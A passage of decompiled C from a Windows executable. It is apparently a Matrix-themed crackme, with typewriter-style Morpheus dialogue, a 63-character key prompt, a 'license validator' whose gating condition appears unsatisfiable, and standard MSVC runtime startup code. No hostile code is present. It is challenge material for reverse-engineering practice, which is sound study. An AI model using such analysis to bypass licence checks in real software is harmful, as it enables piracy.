    FUN_14000ce08(0x140027768);
    SetConsoleTextAttribute(DAT_14004cc68,2);
    FUN_1400028e0();
    Sleep(500);
    cVar1 = '\n';
    pcVar8 = "\n\n  Morpheus:\n\n";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x28);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    Sleep(400);
    cVar1 = ' ';
    pcVar8 = "  \"This is your last chance.\n";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x2d);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    Sleep(300);
    cVar1 = ' ';
    pcVar8 = "   After this, there is no turning back.\"\n\n";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x28);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    Sleep(600);
    pcVar10 = "  \"You take the ";
    cVar1 = ' ';
    pcVar8 = "  \"You take the ";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x23);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    SetConsoleTextAttribute(DAT_14004cc68,0xf);
    cVar1 = 'b';
    pcVar8 = "blue pill";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x32);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    SetConsoleTextAttribute(DAT_14004cc68,2);
    cVar1 = ' ';
    pcVar8 = " - the story ends,\n";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x23);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    pcVar8 = "   you wake up in your bed and believe\n";
    cVar1 = ' ';
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x1e);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    pcVar8 = "   whatever you want to believe.\"\n\n";
    cVar1 = ' ';
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x1e);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    Sleep(400);
    cVar1 = ' ';
    do {
      pcVar10 = pcVar10 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x23);
      cVar1 = *pcVar10;
    } while (cVar1 != '\0');
    SetConsoleTextAttribute(DAT_14004cc68,0xc);
    cVar1 = 'r';
    pcVar8 = "red pill";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x32);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    SetConsoleTextAttribute(DAT_14004cc68,2);
    cVar1 = ' ';
    pcVar8 = " - you stay in Wonderland,\n";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x23);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    pcVar8 = "   and I show you how deep\n";
    cVar1 = ' ';
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x1e);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    pcVar8 = "   the rabbit hole goes.\"\n\n";
    cVar1 = ' ';
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x1e);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    Sleep(600);
    uVar4 = 7;
    SetConsoleTextAttribute(DAT_14004cc68,7);
    FUN_140001010(0x1400278d0,uVar4,param_3,param_4);
    FUN_140001010(0x140027900,uVar4,param_3,param_4);
    FUN_140001010(0x140027930,uVar4,param_3,param_4);
    uVar4 = 0xf;
    SetConsoleTextAttribute(DAT_14004cc68,0xf);
    FUN_140001010(0x140027940,uVar4,param_3,param_4);
    uVar4 = 7;
    SetConsoleTextAttribute(DAT_14004cc68,7);
    FUN_140001010(0x140027950,uVar4,param_3,param_4);
    FUN_140001010(0x140027968,uVar4,param_3,param_4);
    uVar4 = 0xc;
    SetConsoleTextAttribute(DAT_14004cc68,0xc);
    FUN_140001010(0x140027978,uVar4,param_3,param_4);
    uVar4 = 7;
    SetConsoleTextAttribute(DAT_14004cc68,7);
    FUN_140001010(0x140027988,uVar4,param_3,param_4);
    FUN_140001010(0x140027900,uVar4,param_3,param_4);
    FUN_140001010(0x1400279a0,uVar4,param_3,param_4);
    uVar4 = 2;
    SetConsoleTextAttribute(DAT_14004cc68,2);
    FUN_140001010(0x1400279d0,uVar4,param_3,param_4);
    SetConsoleTextAttribute(DAT_14004cc68,0xf);
    local_58[0] = 0;
    local_58[1] = 0;
    local_58[2] = 0;
    local_58[3] = 0;
    local_58[4] = 0;
    local_58[5] = 0;
    local_58[6] = 0;
    local_58[7] = 0;
    local_58[8] = 0;
    local_58[9] = 0;
    local_58[10] = 0;
    local_58[0xb] = 0;
    local_58[0xc] = 0;
    local_58[0xd] = 0;
    local_58[0xe] = 0;
    local_58[0xf] = 0;
    local_58[0x10] = 0;
    local_58[0x11] = 0;
    local_58[0x12] = 0;
    local_58[0x13] = 0;
    local_58[0x14] = 0;
    local_58[0x15] = 0;
    local_58[0x16] = 0;
    local_58[0x17] = 0;
    local_58[0x18] = 0;
    local_58[0x19] = 0;
    local_58[0x1a] = 0;
    local_58[0x1b] = 0;
    local_58[0x1c] = 0;
    local_58[0x1d] = 0;
    local_58[0x1e] = 0;
    local_58[0x1f] = 0;
    local_58[0x20] = 0;
    local_58[0x21] = 0;
    local_58[0x22] = 0;
    local_58[0x23] = 0;
    local_58[0x24] = 0;
    local_58[0x25] = 0;
    local_58[0x26] = 0;
    local_58[0x27] = 0;
    local_58[0x28] = 0;
    local_58[0x29] = 0;
    local_58[0x2a] = 0;
    local_58[0x2b] = 0;
    local_58[0x2c] = 0;
    local_58[0x2d] = 0;
    local_58[0x2e] = 0;
    local_58[0x2f] = 0;
    local_58[0x30] = 0;
    local_58[0x31] = 0;
    local_58[0x32] = 0;
    local_58[0x33] = 0;
    local_58[0x34] = 0;
    local_58[0x35] = 0;
    local_58[0x36] = 0;
    local_58[0x37] = 0;
    local_58[0x38] = 0;
    local_58[0x39] = 0;
    local_58[0x3a] = 0;
    local_58[0x3b] = 0;
    local_58[0x3c] = 0;
    local_58[0x3d] = 0;
    local_58[0x3e] = 0;
    local_58[0x3f] = 0;
    p_Var7 = (_iobuf *)FUN_14000a7d0(0);
    uVar4 = 0x3f;
    thunk_FUN_14000cf50((char *)local_58,0x3f,p_Var7);
    FUN_140001010(0x1400279dc,uVar4,p_Var7,param_4);
    uVar4 = 2;
    SetConsoleTextAttribute(DAT_14004cc68,2);
    cVar1 = ' ';
    pcVar8 = "  Initializing license validator";
    do {
      pcVar8 = pcVar8 + 1;
      _fputchar((int)cVar1);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      Sleep(0x14);
      cVar1 = *pcVar8;
    } while (cVar1 != '\0');
    do {
      Sleep(300);
      _fputchar(0x2e);
      pFVar6 = (FILE *)FUN_14000a7d0(1);
      fflush(pFVar6);
      lVar9 = lVar9 + -1;
    } while (lVar9 != 0);
    FUN_140001010(0x1400279dc,uVar4,p_Var7,param_4);
    uVar4 = FUN_140001d90(local_58);
    iVar3 = (int)uVar4;
    if ((((DAT_14004bae4 & DAT_14004bae4 - 1) == DAT_14004bae4) && (1 < DAT_14004bae4)) &&
       ((DAT_14004bae4 & 1) != 0)) {
      bVar2 = FUN_140002680(local_58);
      iVar3 = (int)CONCAT71(extraout_var,bVar2);
    }
    if (((iVar3 == 0) || ((DAT_14004bae4 & DAT_14004bae4 - 1) != DAT_14004bae4)) ||
       ((DAT_14004bae4 < 2 || ((DAT_14004bae4 & 1) == 0)))) {
      Sleep(800);
      SetConsoleTextAttribute(DAT_14004cc68,2);
      cVar1 = ' ';
      pcVar8 = "  ...\n\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(300);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(600);
      cVar1 = ' ';
      pcVar8 = "  The pill dissolves.\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x28);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(500);
      cVar1 = ' ';
      pcVar8 = "  Nothing happens.\n\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x32);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(1000);
      SetConsoleTextAttribute(DAT_14004cc68,0xc);
      cVar1 = ' ';
      pcVar8 = "  \"This is not what you want.\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x2d);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      pcVar8 = "   This is what you are forced to want.\"\n\n";
      cVar1 = ' ';
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x2d);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(800);
      SetConsoleTextAttribute(DAT_14004cc68,2);
      cVar1 = ' ';
      pcVar8 = "  \"Choice is an illusion created between\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x1e);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      pcVar8 = "   those with power and those without.\"\n\n";
      cVar1 = ' ';
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x1e);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(500);
      cVar1 = ' ';
      pcVar8 = "  \"You think you came here by choice?\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x23);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      pcVar8 = "   You came here because you were told to.\"\n\n";
      cVar1 = ' ';
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x23);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(1000);
      SetConsoleTextAttribute(DAT_14004cc68,7);
      cVar1 = ' ';
      pcVar8 = "  [ The screen fades to black... ]\n\n";
      do {
        pcVar8 = pcVar8 + 1;
        _fputchar((int)cVar1);
        pFVar6 = (FILE *)FUN_14000a7d0(1);
        fflush(pFVar6);
        Sleep(0x32);
        cVar1 = *pcVar8;
      } while (cVar1 != '\0');
      Sleep(2000);
    }
    else {
      SetConsoleTextAttribute(DAT_14004cc68,2);
      FUN_140001010(0x140047030,&DAT_140027a04,p_Var7,param_4);
    }
    SetConsoleTextAttribute(DAT_14004cc68,local_78.wAttributes);
    return 0;
  }
  FUN_140001060();
  CoInitializeEx((LPVOID)0x0,2);
  FUN_140003980();
  CoUninitialize();
                    /* WARNING: Subroutine does not return */
  ExitProcess(0);
}


// Function: FUN_140004a00

void FUN_140004a00(longlong *param_1)

{
  if ((longlong *)*param_1 != (longlong *)0x0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
  }
  return;
}


// Function: _com_error

/* Library Function - Single Match
    public: __cdecl _com_error::_com_error(class _com_error const & __ptr64) __ptr64
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

_com_error * __thiscall _com_error::_com_error(_com_error *this,_com_error *param_1)

{
  longlong lVar1;
  
  *(undefined ***)this = &PTR_FUN_14001f460;
  *(undefined4 *)(this + 8) = *(undefined4 *)(param_1 + 8);
  lVar1 = *(longlong *)(param_1 + 0x10);
  *(longlong *)(this + 0x10) = lVar1;
  *(undefined8 *)(this + 0x18) = 0;
  if (lVar1 != 0) {
    (*(code *)PTR__guard_dispatch_icall_14001f390)();
  }
  return this;
}


// Function: FUN_140004a70

undefined8 * FUN_140004a70(undefined8 *param_1,undefined4 param_2,longlong *param_3,char param_4)

{
  *param_1 = &PTR_FUN_14001f460;
  *(undefined4 *)(param_1 + 1) = param_2;
  param_1[2] = param_3;
  param_1[3] = 0;
  if ((param_3 != (longlong *)0x0) && (param_4 != '\0')) {
    (*(code *)PTR__guard_dispatch_icall_14001f390)(param_3);
  }
  return param_1;
}


// Function: FUN_140004ac0

void FUN_140004ac0(undefined8 *param_1)

{
  *param_1 = &PTR_FUN_14001f460;
  if (param_1[2] != 0) {
    (*(code *)PTR__guard_dispatch_icall_14001f390)();
  }
  if ((HLOCAL)param_1[3] != (HLOCAL)0x0) {
                    /* WARNING: Could not recover jumptable at 0x000140004af7. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    LocalFree((HLOCAL)param_1[3]);
    return;
  }
  return;
}


// Function: FUN_140004b10

undefined8 * FUN_140004b10(undefined8 *param_1,ulonglong param_2)

{
  *param_1 = &PTR_FUN_14001f460;
  if (param_1[2] != 0) {
    (*(code *)PTR__guard_dispatch_icall_14001f390)();
  }
  if ((HLOCAL)param_1[3] != (HLOCAL)0x0) {
    LocalFree((HLOCAL)param_1[3]);
  }
  if ((param_2 & 1) != 0) {
    thunk_FUN_14000f150(param_1);
  }
  return param_1;
}


// Function: FUN_140004b70

void FUN_140004b70(undefined4 param_1,longlong *param_2)

{
  longlong local_28 [5];
  
  FUN_140004a70(local_28,param_1,param_2,'\0');
                    /* WARNING: Subroutine does not return */
  FUN_140006c4c(local_28,&DAT_1400495c0);
}


// Function: __security_check_cookie

/* WARNING: This is an inlined function */

void __cdecl __security_check_cookie(uintptr_t _StackCookie)

{
  if ((_StackCookie == DAT_14004b040) && ((short)(_StackCookie >> 0x30) == 0)) {
    return;
  }
  FUN_140004c04();
  return;
}


// Function: __raise_securityfailure

/* Library Function - Single Match
    __raise_securityfailure
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __raise_securityfailure(_EXCEPTION_POINTERS *param_1)

{
  HANDLE hProcess;
  
  SetUnhandledExceptionFilter((LPTOP_LEVEL_EXCEPTION_FILTER)0x0);
  UnhandledExceptionFilter(param_1);
  hProcess = GetCurrentProcess();
                    /* WARNING: Could not recover jumptable at 0x000140004bfd. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  TerminateProcess(hProcess,0xc0000409);
  return;
}


// Function: FUN_140004c04

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140004c04(void)

{
  code *pcVar1;
  BOOL BVar2;
  undefined1 *puVar3;
  undefined1 auStack_38 [8];
  undefined1 auStack_30 [48];
  
  puVar3 = auStack_38;
  BVar2 = IsProcessorFeaturePresent(0x17);
  if (BVar2 != 0) {
    pcVar1 = (code *)swi(0x29);
    (*pcVar1)(2);
    puVar3 = auStack_30;
  }
  *(undefined8 *)(puVar3 + -8) = 0x140004c2f;
  FUN_140004dfc((PCONTEXT)&DAT_14004bc30);
  _DAT_14004bba0 = *(undefined8 *)(puVar3 + 0x38);
  _DAT_14004bcc8 = puVar3 + 0x40;
  _DAT_14004bcb0 = *(undefined8 *)(puVar3 + 0x40);
  _DAT_14004bb90 = 0xc0000409;
  _DAT_14004bb94 = 1;
  _DAT_14004bba8 = 1;
  DAT_14004bbb0 = 2;
  *(undefined8 *)(puVar3 + 0x20) = DAT_14004b040;
  *(undefined8 *)(puVar3 + 0x28) = DAT_14004b080;
  *(undefined8 *)(puVar3 + -8) = 0x140004cd1;
  DAT_14004bd28 = _DAT_14004bba0;
  __raise_securityfailure((_EXCEPTION_POINTERS *)&PTR_DAT_14001f468);
  return;
}


// Function: FUN_140004cd8

void FUN_140004cd8(void)

{
  FUN_140004cec(8);
  return;
}


// Function: FUN_140004cec

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140004cec(undefined4 param_1)

{
  code *pcVar1;
  BOOL BVar2;
  undefined1 *puVar3;
  undefined1 auStack_28 [8];
  undefined1 auStack_20 [32];
  
  puVar3 = auStack_28;
  BVar2 = IsProcessorFeaturePresent(0x17);
  if (BVar2 != 0) {
    pcVar1 = (code *)swi(0x29);
    (*pcVar1)(param_1);
    puVar3 = auStack_20;
  }
  *(undefined8 *)(puVar3 + -8) = 0x140004d17;
  FUN_140004d8c((PCONTEXT)&DAT_14004bc30);
  _DAT_14004bba0 = *(undefined8 *)(puVar3 + 0x28);
  _DAT_14004bcc8 = puVar3 + 0x30;
  _DAT_14004bb90 = 0xc0000409;
  _DAT_14004bb94 = 1;
  _DAT_14004bba8 = 1;
  DAT_14004bbb0 = (ulonglong)*(uint *)(puVar3 + 0x30);
  *(undefined8 *)(puVar3 + -8) = 0x140004d83;
  DAT_14004bd28 = _DAT_14004bba0;
  __raise_securityfailure((_EXCEPTION_POINTERS *)&PTR_DAT_14001f468);
  return;
}


// Function: FUN_140004d8c

void FUN_140004d8c(PCONTEXT param_1)

{
  DWORD64 ControlPc;
  PRUNTIME_FUNCTION FunctionEntry;
  DWORD64 local_res8;
  ulonglong local_res10;
  PVOID local_res18;
  
  RtlCaptureContext();
  ControlPc = param_1->Rip;
  FunctionEntry = RtlLookupFunctionEntry(ControlPc,&local_res8,(PUNWIND_HISTORY_TABLE)0x0);
  if (FunctionEntry != (PRUNTIME_FUNCTION)0x0) {
    RtlVirtualUnwind(0,local_res8,ControlPc,FunctionEntry,param_1,&local_res18,&local_res10,
                     (PKNONVOLATILE_CONTEXT_POINTERS)0x0);
  }
  return;
}


// Function: FUN_140004dfc

void FUN_140004dfc(PCONTEXT param_1)

{
  DWORD64 ControlPc;
  PRUNTIME_FUNCTION FunctionEntry;
  int iVar1;
  DWORD64 local_res8;
  ulonglong local_res10;
  PVOID local_res18 [2];
  
  RtlCaptureContext();
  ControlPc = param_1->Rip;
  iVar1 = 0;
  do {
    FunctionEntry = RtlLookupFunctionEntry(ControlPc,&local_res8,(PUNWIND_HISTORY_TABLE)0x0);
    if (FunctionEntry == (PRUNTIME_FUNCTION)0x0) {
      return;
    }
    RtlVirtualUnwind(0,local_res8,ControlPc,FunctionEntry,param_1,local_res18,&local_res10,
                     (PKNONVOLATILE_CONTEXT_POINTERS)0x0);
    iVar1 = iVar1 + 1;
  } while (iVar1 < 2);
  return;
}


// Function: FUN_140004e70

void FUN_140004e70(void)

{
  code *pcVar1;
  bool bVar2;
  char cVar3;
  undefined8 uVar4;
  undefined4 *puVar5;
  ulonglong uVar6;
  undefined7 extraout_var;
  
  FUN_14000d77c(1);
  uVar4 = FUN_14000550c();
  _set_fmode((int)uVar4);
  uVar4 = FUN_140005500();
  puVar5 = (undefined4 *)FUN_14000e49c();
  *puVar5 = (int)uVar4;
  uVar4 = __scrt_initialize_onexit_tables(1);
  if ((char)uVar4 != '\0') {
    FUN_140005790();
    atexit(FUN_1400057cc);
    uVar4 = FUN_140005504();
    uVar6 = FUN_14000da34((int)uVar4);
    if ((int)uVar6 == 0) {
      FUN_140005514();
      bVar2 = FUN_14000554c();
      if ((int)CONCAT71(extraout_var,bVar2) != 0) {
        FUN_14000d7f0(0x140005500);
      }
      _guard_check_icall();
      _guard_check_icall();
      uVar4 = FUN_140005500();
      _configthreadlocale((int)uVar4);
      cVar3 = FUN_140005524();
      if (cVar3 != '\0') {
        thunk_FUN_14000dbb4();
      }
      FUN_140005500();
      uVar4 = thunk_FUN_140005500();
      if ((int)uVar4 == 0) {
        return;
      }
    }
  }
  FUN_140005574(7);
  pcVar1 = (code *)swi(3);
  (*pcVar1)();
  return;
}


// Function: FUN_140004f28

undefined8 FUN_140004f28(void)

{
  FUN_140005530();
  return 0;
}


// Function: FUN_140004f38

void FUN_140004f38(void)

{
  undefined8 uVar1;
  
  FUN_14000571c();
  uVar1 = FUN_140005500();
  FUN_14000e470((uint)uVar1);
  return;
}


// Function: __scrt_common_main_seh

/* Library Function - Single Match
    int __cdecl __scrt_common_main_seh(void)
   
   Library: Visual Studio 2019 Release */

int __cdecl __scrt_common_main_seh(void)

{
  bool bVar1;
  bool bVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  longlong *plVar5;
  ulonglong uVar6;
  ulonglong *puVar7;
  undefined8 *puVar8;
  uint *puVar9;
  uint uVar10;
  undefined8 unaff_RBX;
  undefined8 in_R9;
  
  uVar10 = (uint)unaff_RBX;
  uVar3 = FUN_14000524c(1);
  if ((char)uVar3 == '\0') {
    FUN_140005574(7);
  }
  else {
    bVar1 = false;
    uVar3 = __scrt_acquire_startup_lock();
    uVar10 = (uint)CONCAT71((int7)((ulonglong)unaff_RBX >> 8),(char)uVar3);
    if (DAT_14004c100 != 1) {
      if (DAT_14004c100 == 0) {
        DAT_14004c100 = 1;
        uVar4 = FUN_14000dfa8((undefined8 *)&DAT_14001f3d0,(undefined8 *)&DAT_14001f408);
        if ((int)uVar4 != 0) {
          return 0xff;
        }
        FUN_14000df70((undefined8 *)&DAT_14001f3b8,(undefined8 *)&DAT_14001f3c8);
        DAT_14004c100 = 2;
      }
      else {
        bVar1 = true;
      }
      __scrt_release_startup_lock((char)uVar3);
      plVar5 = (longlong *)FUN_140005558();
      if ((*plVar5 != 0) && (uVar6 = FUN_140005314((longlong)plVar5), (char)uVar6 != '\0')) {
        (*(code *)PTR__guard_dispatch_icall_14001f390)(0,2);
      }
      puVar7 = (ulonglong *)FUN_140005560();
      if ((*puVar7 != 0) && (uVar6 = FUN_140005314((longlong)puVar7), (char)uVar6 != '\0')) {
        FUN_14000e288(*puVar7);
      }
      uVar4 = FID_conflict__get_initial_narrow_environment();
      puVar8 = FUN_14000e340();
      uVar3 = *puVar8;
      puVar9 = (uint *)FUN_14000e338();
      uVar3 = FUN_140003f80((ulonglong)*puVar9,uVar3,uVar4,in_R9);
      uVar10 = (uint)uVar3;
      bVar2 = FUN_1400056c8();
      if (bVar2) {
        if (!bVar1) {
          _cexit();
        }
        __scrt_uninitialize_crt(true,'\0');
        return uVar10;
      }
      goto LAB_1400050c0;
    }
  }
  FUN_140005574(7);
LAB_1400050c0:
  FUN_14000e2c4(uVar10);
                    /* WARNING: Subroutine does not return */
  FUN_14000e27c(uVar10);
}


// Function: entry

void entry(void)

{
  FUN_140005450();
  __scrt_common_main_seh();
  return;
}


// Function: _guard_check_icall

void _guard_check_icall(void)

{
  return;
}


// Function: FUN_1400050f0

undefined8 * FUN_1400050f0(undefined8 *param_1,ulonglong param_2)

{
  *param_1 = type_info::vftable;
  if ((param_2 & 1) != 0) {
    thunk_FUN_14000f150(param_1);
  }
  return param_1;
}


// Function: __GSHandlerCheck_SEH

/* Library Function - Single Match
    __GSHandlerCheck_SEH
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __GSHandlerCheck_SEH
               (PEXCEPTION_RECORD param_1,PVOID param_2,longlong param_3,longlong *param_4)

{
  uint uVar1;
  uint *puVar2;
  
  puVar2 = (uint *)param_4[7];
  uVar1 = *puVar2;
  FUN_140005838(param_2,(longlong)param_4);
  if ((puVar2[(ulonglong)uVar1 * 4 + 1] & ((param_1->ExceptionFlags & 0x66) != 0) + 1) != 0) {
    FUN_14000684c(param_1,param_2,param_3,param_4);
  }
  return;
}


// Function: __chkstk

/* WARNING: This is an inlined function */
/* Library Function - Single Match
    __chkstk
   
   Libraries: Visual Studio 2005, Visual Studio 2008, Visual Studio 2010, Visual Studio 2012 */

void __chkstk(void)

{
  undefined1 *in_RAX;
  undefined1 *puVar1;
  undefined1 *puVar2;
  undefined1 local_res8 [32];
  
  puVar1 = local_res8 + -(longlong)in_RAX;
  if (local_res8 < in_RAX) {
    puVar1 = (undefined1 *)0x0;
  }
  if (puVar1 < StackLimit) {
    puVar2 = StackLimit;
    do {
      puVar2 = puVar2 + -0x1000;
      *puVar2 = 0;
    } while ((undefined1 *)((ulonglong)puVar1 & 0xfffffffffffff000) != puVar2);
  }
  return;
}


// Function: __scrt_acquire_startup_lock

/* Library Function - Single Match
    __scrt_acquire_startup_lock
   
   Library: Visual Studio 2019 Release */

ulonglong __scrt_acquire_startup_lock(void)

{
  ulonglong uVar1;
  bool bVar2;
  undefined7 extraout_var;
  ulonglong uVar3;
  
  bVar2 = __scrt_is_ucrt_dll_in_use();
  uVar3 = CONCAT71(extraout_var,bVar2);
  if ((int)uVar3 == 0) {
LAB_14000523e:
    uVar3 = uVar3 & 0xffffffffffffff00;
  }
  else {
    do {
      uVar3 = 0;
      LOCK();
      bVar2 = DAT_14004c108 == 0;
      uVar1 = *(ulonglong *)((longlong)Self + 8);
      if (!bVar2) {
        uVar3 = DAT_14004c108;
        uVar1 = DAT_14004c108;
      }
      DAT_14004c108 = uVar1;
      UNLOCK();
      if (bVar2) goto LAB_14000523e;
    } while (*(ulonglong *)((longlong)Self + 8) != uVar3);
    uVar3 = CONCAT71((int7)(uVar3 >> 8),1);
  }
  return uVar3;
}


// Function: FUN_14000524c

ulonglong FUN_14000524c(int param_1)

{
  ulonglong uVar1;
  undefined8 uVar2;
  
  if (param_1 == 0) {
    DAT_14004c110 = 1;
  }
  FUN_140005898();
  uVar1 = __vcrt_initialize();
  if ((char)uVar1 != '\0') {
    uVar2 = FUN_14000e9d4();
    if ((char)uVar2 != '\0') {
      return CONCAT71((int7)((ulonglong)uVar2 >> 8),1);
    }
    uVar1 = __vcrt_uninitialize('\0');
  }
  return uVar1 & 0xffffffffffffff00;
}


// Function: __scrt_initialize_onexit_tables

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */
/* Library Function - Single Match
    __scrt_initialize_onexit_tables
   
   Library: Visual Studio 2019 Release */

undefined8 __scrt_initialize_onexit_tables(uint param_1)

{
  code *pcVar1;
  bool bVar2;
  ulonglong in_RAX;
  undefined7 extraout_var;
  undefined8 uVar3;
  
  if (DAT_14004c111 == '\0') {
    if (1 < param_1) {
      FUN_140005574(5);
      pcVar1 = (code *)swi(3);
      uVar3 = (*pcVar1)();
      return uVar3;
    }
    bVar2 = __scrt_is_ucrt_dll_in_use();
    if (((int)CONCAT71(extraout_var,bVar2) == 0) || (param_1 != 0)) {
      in_RAX = 0xffffffffffffffff;
      DAT_14004c118 = _DAT_14001f490;
      uRam000000014004c120 = _UNK_14001f498;
      _DAT_14004c128 = 0xffffffffffffffff;
      _DAT_14004c130 = _DAT_14001f490;
      uRam000000014004c138 = _UNK_14001f498;
      _DAT_14004c140 = 0xffffffffffffffff;
    }
    else {
      in_RAX = _initialize_onexit_table(&DAT_14004c118);
      if (((int)in_RAX != 0) ||
         (in_RAX = _initialize_onexit_table((longlong *)&DAT_14004c130), (int)in_RAX != 0)) {
        return in_RAX & 0xffffffffffffff00;
      }
    }
    DAT_14004c111 = '\x01';
  }
  return CONCAT71((int7)(in_RAX >> 8),1);
}


// Function: FUN_140005314

ulonglong FUN_140005314(longlong param_1)

{
  word *pwVar1;
  ulonglong uVar2;
  uint7 uVar3;
  longlong lVar4;
  word *pwVar5;
  
  uVar2 = 0x5a4d;
  if (IMAGE_DOS_HEADER_140000000.e_magic == (char  [2])0x5a4d) {
    lVar4 = (longlong)(int)IMAGE_DOS_HEADER_140000000.e_lfanew;
    if ((*(int *)(IMAGE_DOS_HEADER_140000000.e_magic + lVar4) == 0x4550) &&
       (uVar2 = 0x20b,
       *(short *)((longlong)IMAGE_DOS_HEADER_140000000.e_res_4_ + lVar4 + -4) == 0x20b)) {
      pwVar5 = (word *)(IMAGE_DOS_HEADER_140000000.e_magic + lVar4 +
                       (ulonglong)
                       *(ushort *)((longlong)IMAGE_DOS_HEADER_140000000.e_res_4_ + lVar4 + -8) +
                       0x18);
      uVar2 = (ulonglong)*(ushort *)(IMAGE_DOS_HEADER_140000000.e_magic + lVar4 + 6);
      pwVar1 = pwVar5 + uVar2 * 0x14;
      for (; pwVar5 != pwVar1; pwVar5 = pwVar5 + 0x14) {
        if (((ulonglong)*(uint *)(pwVar5 + 6) <= param_1 - 0x140000000U) &&
           (uVar2 = (ulonglong)(*(int *)(pwVar5 + 4) + *(uint *)(pwVar5 + 6)),
           param_1 - 0x140000000U < uVar2)) goto LAB_14000538a;
      }
      pwVar5 = (word *)0x0;
LAB_14000538a:
      if (pwVar5 == (word *)0x0) {
        return uVar2 & 0xffffffffffffff00;
      }
      uVar3 = (uint7)(uVar2 >> 8);
